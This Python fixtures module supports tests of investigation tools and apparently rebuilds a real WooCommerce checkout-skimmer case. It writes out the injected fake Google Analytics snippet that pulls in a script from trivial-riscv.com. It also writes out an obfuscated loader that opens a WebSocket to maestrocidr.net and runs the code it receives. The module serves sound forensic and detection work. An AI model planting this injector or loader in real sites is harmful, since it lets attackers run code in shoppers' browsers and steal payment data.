"""Fixtures for the investigation tools (``src/investigate``), built from the field case.

The indicators and the injector are the real ones from the case: a WooCommerce checkout page held a
WPBakery Raw JS element whose decoded body is a fake Google Analytics snippet; its base64 argument
is the loader's URL (trivial-riscv.com), and the loader holds its WebSocket URL (maestrocidr.net)
as base64 of the reversed string. These are inert strings here: nothing in the tests fetches or
runs them (the browser test builds the same chain pointed at localhost).

Test modules import from here as ``from investigate_fixtures import ...``.
"""
import base64
import json
from urllib.parse import quote

LOADER_HOST = "trivial-riscv.com"
LOADER_URL = "https://trivial-riscv.com/jquery/data.js"
SOCKET_HOST = "maestrocidr.net"
SOCKET_URL = "wss://maestrocidr.net/ws"


def b64(text):
    return base64.b64encode(text.encode("utf-8")).decode("ascii")


def rawurlencode(text):
    """PHP's rawurlencode: everything but A-Z a-z 0-9 - _ . ~ as %XX."""
    return quote(text, safe="")


def wpbakery(html, tag="vc_raw_js"):
    """A WPBakery Raw JS / Raw HTML element as WPBakery stores it: base64(rawurlencode(html))."""
    return "[{0}]{1}[/{0}]".format(tag, b64(rawurlencode(html)))


def fake_ga(script_url=LOADER_URL):
    """The injector: an (i,s,o,g,r) Google Analytics look-alike whose base64 argument is the real
    script URL and whose google-analytics.com argument is never used."""
    return ("<script>(function(i, s, o, g, r) {window.addEventListener('load', function () {"
            "a = s.createElement(o);a.async = 1;a.src = atob(r);s.body.appendChild(a);});})"
            "(window, document, 'script', 'https://www.google-analytics.com/analytics.js', "
            "'" + b64(script_url) + "');</script>")


INJECTOR_B64_ARG = b64(LOADER_URL)

POST_CONTENT = ("[vc_row][vc_column][vc_column_text]<p>Checkout</p>[/vc_column_text]"
                + wpbakery(fake_ga()) +
                "[/vc_column][/vc_row]\n[woocommerce_checkout]")

GENUINE_GA = ("<script>(function(i,s,o,g,r,a,m){i['GoogleAnalyticsObject']=r;i[r]=i[r]||function(){"
              "(i[r].q=i[r].q||[]).push(arguments)},i[r].l=1*new Date();a=s.createElement(o),"
              "m=s.getElementsByTagName(o)[0];a.async=1;a.src=g;m.parentNode.insertBefore(a,m)"
              "})(window,document,'script','https://www.google-analytics.com/analytics.js','ga');"
              "ga('create', 'UA-12345678-1', 'auto');ga('send', 'pageview');</script>")

GENUINE_GTM = ("<script>(function(w,d,s,l,i){w[l]=w[l]||[];w[l].push({'gtm.start':"
               "new Date().getTime(),event:'gtm.js'});var f=d.getElementsByTagName(s)[0],"
               "j=d.createElement(s),dl=l!='dataLayer'?'&l='+l:'';j.async=true;j.src="
               "'https://www.googletagmanager.com/gtm.js?id='+i+dl;f.parentNode.insertBefore(j,f);"
               "})(window,document,'script','dataLayer','GTM-ABC1234');</script>")

GENUINE_GTAG = ('<script async src="https://www.googletagmanager.com/gtag/js?id=G-ABCDEF1234"></script>\n'
                "<script>\n  window.dataLayer = window.dataLayer || [];\n"
                "  function gtag(){dataLayer.push(arguments);}\n  gtag('js', new Date());\n\n"
                "  gtag('config', 'G-ABCDEF1234');\n</script>")


def loader_js(socket_url=SOCKET_URL):
    """An obfuscator.io-style loader (static fixture, never run): string-array function with its
    rotation IIFE, an RC4 decoder, the self-defending regex, the socket URL as base64 of the
    reversed string, the code from the socket run with new Function (Blob script as fallback) and
    the script removing itself."""
    hidden = b64(socket_url[::-1])
    return (
        "function _0x3a1f(){var _0x5c2e=['" + hidden + "','onmessage','parse','code','send','stringify',"
        "'start','host','(((.+)+)+)+$'];_0x3a1f=function(){return _0x5c2e;};return _0x3a1f();}"
        "(function(_0x4b2d,_0x1e7a){var _0x2f9c=_0x4b2d();while(!![]){try{var _0x51d0=parseInt('1');"
        "if(_0x51d0===_0x1e7a)break;else _0x2f9c['push'](_0x2f9c['shift']());}catch(_0x3d4e){"
        "_0x2f9c['push'](_0x2f9c['shift']());}}}(_0x3a1f,0x1a2b3));"
        "var _0x1b5e=function(_0x2d8f,_0x4b81){var _0x5a3c=[],_0x10c4=0x0,_0x3e1a,_0x2c7b='',_0x4f9e='';"
        "var _0x6a1d='abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789+/=';"
        "for(_0x3e1a=0x0;_0x3e1a<0x100;_0x3e1a++){_0x5a3c[_0x3e1a]=_0x3e1a;}"
        "for(_0x3e1a=0x0;_0x3e1a<0x100;_0x3e1a++){_0x10c4=(_0x10c4+_0x5a3c[_0x3e1a]+"
        "_0x4b81['charCodeAt'](_0x3e1a%_0x4b81['length']))%0x100;}return _0x2c7b;};"
        "(function(){var _0xws=new WebSocket(atob(_0x3a1f()[0x0])['split']('')['reverse']()['join'](''));"
        "_0xws['onopen']=function(){_0xws['send'](JSON['stringify']({'method':'start','host':location['host']}));};"
        "_0xws['onmessage']=function(_0xe){var _0xd=JSON['parse'](_0xe['data']);try{new Function(_0xd['code'])();}"
        "catch(_0xx){var _0xb=new Blob([_0xd['code']],{'type':'text/javascript'});"
        "var _0xs=document['createElement']('script');_0xs['src']=URL['createObjectURL'](_0xb);"
        "document['head']['appendChild'](_0xs);}};document.currentScript.remove();})();")


def checkout_html(extra_head="", one_line_snippet=None):
    """A served WooCommerce checkout page with the injector on its own line (line 7)."""
    snippet = one_line_snippet if one_line_snippet is not None else fake_ga()
    return ("<!DOCTYPE html>\n<html lang=\"en-US\">\n<head>\n<meta charset=\"UTF-8\">\n"
            "<title>Checkout – Shop</title>\n" + extra_head +
            "<script src=\"https://shop.example/wp-includes/js/jquery/jquery.min.js?ver=3.7.1\"></script>\n"
            + snippet + "\n</head>\n<body class=\"woocommerce-checkout woocommerce-page\">\n"
            "<form name=\"checkout\" class=\"checkout woocommerce-checkout\"></form>\n</body>\n</html>\n")


def cart_html():
    return ("<!DOCTYPE html>\n<html lang=\"en-US\">\n<head>\n<meta charset=\"UTF-8\">\n"
            "<title>Cart – Shop</title>\n"
            "<script src=\"https://shop.example/wp-includes/js/jquery/jquery.min.js?ver=3.7.1\"></script>\n"
            "</head>\n<body class=\"woocommerce-cart woocommerce-page\">\n"
            "<a href=\"https://shop.example/checkout/\" class=\"checkout-button button alt wc-forward\">Proceed</a>\n"
            "</body>\n</html>\n")


def sql_string(value):
    """A MySQL string literal as mysqldump writes it."""
    escaped = (value.replace("\\", "\\\\").replace("'", "\\'").replace("\n", "\\n").replace("\r", "\\r")
               .replace("\0", "\\0"))
    return "'" + escaped + "'"


def sql_value(value):
    if value is None:
        return "NULL"
    if isinstance(value, (int, float)):
        return str(value)
    return sql_string(value)


def sql_dump(tables):
    """A small mysqldump-style export: ``{table: (columns, [rows])}``."""
    out = ["-- MySQL dump 10.13  Distrib 8.0, for Linux (x86_64)", "/*!40101 SET NAMES utf8mb4 */;", ""]
    for table, (columns, rows) in tables.items():
        out.append("DROP TABLE IF EXISTS `{}`;".format(table))
        out.append("CREATE TABLE `{}` (".format(table))
        out.extend("  `{}` longtext,".format(c) for c in columns)
        out.append("  PRIMARY KEY (`{}`)".format(columns[0]))
        out.append(") ENGINE=InnoDB DEFAULT CHARSET=utf8mb4;")
        if rows:
            out.append("INSERT INTO `{}` VALUES {};".format(
                table, ",".join("(" + ",".join(sql_value(v) for v in row) + ")" for row in rows)))
        out.append("")
    return "\n".join(out) + "\n"


POST_COLUMNS = ["ID", "post_author", "post_date", "post_content", "post_title", "post_excerpt", "post_status",
                "post_name", "post_modified", "post_parent", "post_type"]


def case_dump():
    """The case as a database export: the checkout page (ID 8) holds the injector, added in its
    second revision by user 3, a fresh administrator account."""
    clean = "[vc_row][vc_column][vc_column_text]<p>Checkout</p>[/vc_column_text][/vc_column][/vc_row]\n[woocommerce_checkout]"
    posts = [
        [8, 1, "2024-01-10 10:00:00", POST_CONTENT, "Checkout", "", "publish", "checkout", "2026-11-20 03:14:00", 0, "page"],
        [9, 1, "2024-01-10 10:00:00", "[woocommerce_cart]", "Cart", "", "publish", "cart", "2024-01-10 10:00:00", 0, "page"],
        [120, 1, "2024-01-10 10:00:00", clean, "Checkout", "", "inherit", "8-revision-v1", "2024-01-10 10:00:00", 8, "revision"],
        [431, 3, "2026-11-20 03:14:00", POST_CONTENT, "Checkout", "", "inherit", "8-revision-v1", "2026-11-20 03:14:00", 8, "revision"],
        [15, 1, "2024-02-01 09:00:00", GENUINE_GA + GENUINE_GTM, "About", "", "publish", "about", "2024-02-01 09:00:00", 0, "page"],
    ]
    options = [
        [1, "siteurl", "https://shop.example", "yes"],
        [2, "home", "https://shop.example", "yes"],
        [30, "woocommerce_checkout_page_id", "8", "yes"],
        [31, "woocommerce_cart_page_id", "9", "yes"],
        [77, "widget_custom_html", 'a:1:{i:2;a:2:{s:5:"title";s:0:"";s:7:"content";s:%d:"%s";}}' % (
            len(GENUINE_GTAG), GENUINE_GTAG), "yes"],
    ]
    users = [
        [1, "shopowner", "owner@shop.example", "2023-12-01 08:00:00", "Shop Owner"],
        [3, "wp_support_7", "support7@mail.invalid", "2026-11-19 22:41:05", "Support"],
    ]
    usermeta = [
        [1, 1, "wp_capabilities", 'a:1:{s:13:"administrator";b:1;}'],
        [2, 3, "wp_capabilities", 'a:1:{s:13:"administrator";b:1;}'],
        [3, 3, "session_tokens", 'a:1:{s:64:"' + "a" * 64 + '";a:4:{s:10:"expiration";i:1764000000;'
                                 's:2:"ip";s:11:"203.0.113.9";s:2:"ua";s:7:"curl/8.";s:5:"login";i:1763591999;}}'],
    ]
    return sql_dump({
        "wp_options": (["option_id", "option_name", "option_value", "autoload"], options),
        "wp_posts": (POST_COLUMNS, posts),
        "wp_postmeta": (["meta_id", "post_id", "meta_key", "meta_value"],
                        [[900, 8, "_wpb_shortcodes_custom_css", ""], [901, 15, "_edit_lock", "1700000000:1"]]),
        "wp_users": (["ID", "user_login", "user_email", "user_registered", "display_name"], users),
        "wp_usermeta": (["umeta_id", "user_id", "meta_key", "meta_value"], usermeta),
    })


def socket_message(code):
    return json.dumps({"code": code})
